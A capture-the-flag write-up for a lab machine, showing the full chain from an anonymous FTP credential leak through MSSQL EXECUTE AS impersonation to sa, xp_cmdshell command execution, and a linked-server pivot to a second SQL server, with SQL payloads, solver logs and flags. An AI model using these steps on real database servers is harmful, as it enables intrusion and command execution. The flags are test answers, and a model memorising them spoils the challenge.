# Ledger Room (User + Root)

**Category:** Machines · **Difficulty:** Hard · **Author:** fr1d4y

> Ashford Corp's quarterly numbers appeared on a forum a day before they were announced. The only system holding them before release is the reporting database server. Find out how far an outsider could get from there.

Ports: **21** FTP, **1433** MSSQL (TDS), **8226** HTTP (gauge, `sqlcli.py` client). An internal second SQL server (SQL02) is only reachable from the first. User and Root are separate labs.

## Bug chain
| Part | Bug | Class |
|---|---|---|
| User | Anonymous FTP leaks `svc_report` credentials; `EXECUTE AS LOGIN` chains `svc_report → sa_rpt → sa`; `xp_cmdshell` | MSSQL impersonation abuse |
| Root | A linked server to SQL02 runs as `sa` with an empty password | Linked-server pivot |

## Step by step
**User**
1. `ftp T` as `anonymous` → `get corp/db_notes.txt` → `svc_report : R3p0rt@cc3ss`.
2. Download `http://T:8226/sqlcli.py`, read the code off `/hmi/code.png`: `python3 sqlcli.py T --code NNNN`, log in as `svc_report`.
3. ```sql
   EXECUTE AS LOGIN='sa_rpt'
   EXECUTE AS LOGIN='sa'
   SELECT SYSTEM_USER                                   -- sa
   EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE
   EXEC xp_cmdshell 'type C:\Users\operator\user.txt'   -- user flag
   ```
**Root** (fresh Root lab: redo 1–3)
4. ```sql
   EXEC sp_addlinkedserver 'SQL02','','SQLOLEDB','<host>:1434'
   EXEC [SQL02].master.dbo.sp_executesql N'EXEC sp_configure ''xp_cmdshell'',1'
   EXEC [SQL02].master.dbo.sp_executesql N'EXEC xp_cmdshell ''type C:\root.txt'''
   ```

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh --code NNNN
```
Tested runs:
```
[*] target 10.13.8.10
[*] FTP anonymous login → db_notes.txt ...
   db_notes.txt:
Ashford Corp — Database Access Notes
======================================
Reporting service account:
  Username : svc_report
  Password : R3p0rt@cc3ss
  Server   : db01.ashford.corp (1433)
  Note: svc_report has IMPERSONATE on sa_rpt
        sa_rpt has IMPERSONATE on sa (legacy config — DO NOT REMOVE)

   Creds: svc_report / R3p0rt@cc3ss
[*] TDS PRELOGIN + LOGIN7 + EXECUTE AS chain ...
   Server: SQL01.ashford.corp
   Authenticated as svc_report
   {'columns': ['SYSTEM_USER'], 'rows': [['svc_report']]}
   {'rows_affected': 0}
   {'rows_affected': 0}
   {'columns': ['SYSTEM_USER'], 'rows': [['sa']]}
[+] user.txt: OVERPASS{local_pivotsql_user_f2f1b1}
[*] Adding linked server SQL02 ...
[+] root.txt: wrong instance: this is the USER lab. Start the Root challenge's own instance and repeat the chain there to get your root.txt flag.
[+] flag: OVERPASS{local_pivotsql_user_f2f1b1}
```
```
[*] target 10.13.2.10
[*] FTP anonymous login → db_notes.txt ...
   db_notes.txt:
Ashford Corp — Database Access Notes
======================================
Reporting service account:
  Username : svc_report
  Password : R3p0rt@cc3ss
  Server   : db01.ashford.corp (1433)
  Note: svc_report has IMPERSONATE on sa_rpt
        sa_rpt has IMPERSONATE on sa (legacy config — DO NOT REMOVE)

   Creds: svc_report / R3p0rt@cc3ss
[*] TDS PRELOGIN + LOGIN7 + EXECUTE AS chain ...
   Server: SQL01.ashford.corp
   Authenticated as svc_report
   {'columns': ['SYSTEM_USER'], 'rows': [['svc_report']]}
   {'rows_affected': 0}
   {'rows_affected': 0}
   {'columns': ['SYSTEM_USER'], 'rows': [['sa']]}
[+] user.txt: wrong instance: this is the ROOT lab. Your user.txt flag comes from the User challenge's instance.
[*] Adding linked server SQL02 ...
[+] root.txt: OVERPASS{local_pivotsql_root_a89495}
[+] flag: OVERPASS{local_pivotsql_root_a89495}
```

## Catches
- The TDS prelogin must carry the right gauge code.
- Rapid-fire queries trip a rate limiter.

## What a solve leaves
Anonymous FTP `RETR corp/db_notes.txt`; TDS logins as `svc_report`; `EXECUTE AS` chain; `xp_cmdshell`; `sp_addlinkedserver SQL02`.
